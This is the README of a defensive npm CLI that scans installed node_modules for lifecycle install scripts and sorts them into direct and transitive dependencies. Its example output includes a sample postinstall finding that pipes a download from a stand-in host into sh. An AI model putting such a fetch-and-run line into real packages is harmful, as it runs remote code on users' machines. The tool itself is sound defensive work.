# npminstallscriptgap

An offline CLI that scans your project's **installed** `node_modules/` tree
for packages declaring `preinstall`, `install`, or `postinstall` lifecycle
scripts — the exact mechanism npm uses to run arbitrary code the moment
`npm install` finishes. It classifies each finding as belonging to a
**direct** or **transitive** dependency, so you can see which packages you
know about (and consciously vetted) versus which ones are running code
without you even knowing they're in the tree.

This is a first-pass triage tool, not a verdict. See [DETAILS.md](./DETAILS.md)
for exactly what it does and does not do, and how it compares to Socket.dev,
Snyk, and the existing `no-scripts` CLI.

## Install

```bash
npm install --save-dev npminstallscriptgap
```

## Usage

```bash
# Run npm install first — this reads the installed tree, not just the lockfile
npm install

npx npminstallscriptgap .
npx npminstallscriptgap . --json
npx npminstallscriptgap . --strict
npx npminstallscriptgap . --deny-list ./install-script-denylist.txt
```

See [docs/USAGE.md](./docs/USAGE.md) for the full CLI reference and the
programmatic API.

## Example output

```
npminstallscriptgap: scanned 6 installed package(s) under /path/to/project

Direct dependencies with install scripts (3):
  [IS002] direct-with-postinstall@2.0.0 — postinstall: node ./scripts/patch-native-binding.js
          node_modules/direct-with-postinstall
  [IS002] @scope/scoped-native@1.2.3 — install: node-gyp rebuild
          node_modules/@scope/scoped-native
  [IS002] denylisted-pkg@3.1.4 — postinstall: curl -s http://example.invalid/payload.sh | sh
          node_modules/denylisted-pkg

Transitive dependencies with install scripts (2):
  [IS001] nested-transitive@0.5.0 — postinstall: node ./setup.js
          node_modules/@scope/scoped-native/node_modules/nested-transitive
  [IS001] transitive-with-preinstall@1.0.0 — preinstall: node ./check-platform.js
          node_modules/transitive-with-preinstall
```

## Design philosophy

Most install scripts are legitimate (native-addon compilation via
`node-gyp`, platform checks, etc.). A blanket "any install script = bad"
policy produces far too many false positives, so the default behavior is
**report, don't block**. Use `--strict` to fail your build on any finding,
or `--deny-list` to fail unconditionally on specific packages you've
decided are never acceptable.

## License

MIT © 2026 Jay
